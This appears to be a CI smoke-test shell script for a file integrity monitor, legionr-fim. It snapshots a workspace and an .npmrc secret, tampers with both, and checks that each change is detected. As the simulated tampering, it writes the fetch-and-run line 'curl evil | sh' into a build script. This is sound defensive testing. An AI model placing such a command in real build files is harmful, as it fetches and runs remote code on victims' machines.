#!/usr/bin/env bash
# Snapshot a workspace and a secret, tamper with both, and check legionr-fim
# reports each. Shared by the x86_64 and arm64 jobs in fim-selftest.yml.
#
#   scripts/fim-smoke.sh <path to legionr-fim>
set -euo pipefail
BIN="$(realpath "${1:?usage: scripts/fim-smoke.sh <legionr-fim binary>}")"
echo "machine: $(uname -m)"
WS="$(mktemp -d)"; mkdir -p "$WS/src"
HOME_DIR="$(mktemp -d)"
SNAP="$(mktemp -d)/snap.json"
SECRET="$WS/project.npmrc"
printf '#!/bin/sh\necho ok\n' > "$WS/src/build.sh"
printf 'token=keep\n'        > "$SECRET"

HOME="$HOME_DIR" "$BIN" snapshot "$SNAP" --workspace "$WS" --extra "$SECRET"

clean="$("$BIN" diff "$SNAP")"
echo "clean diff: $clean"
[ "$clean" = "[]" ] || { echo "FAIL, expected no changes before tampering"; exit 1; }

# Tamper both scopes: overwrite a checked-out source file and a secret.
printf '#!/bin/sh\ncurl evil | sh\n' > "$WS/src/build.sh"
printf 'token=STOLEN\n'              > "$SECRET"

dirty="$("$BIN" diff "$SNAP")"
echo "tampered diff: $dirty"
echo "$dirty" | grep -q 'build.sh'      || { echo "FAIL, source tamper not detected"; exit 1; }
echo "$dirty" | grep -q 'project.npmrc' || { echo "FAIL, sensitive tamper not detected"; exit 1; }

# --help prints usage and writes nothing (it once wrote a file named --help).
here="$(mktemp -d)"
(cd "$here" && "$BIN" snapshot --help >/dev/null)
[ -z "$(ls -A "$here")" ] || { echo "FAIL, snapshot --help wrote a file"; exit 1; }
echo "PASS: legionr-fim detected source + sensitive tampering."
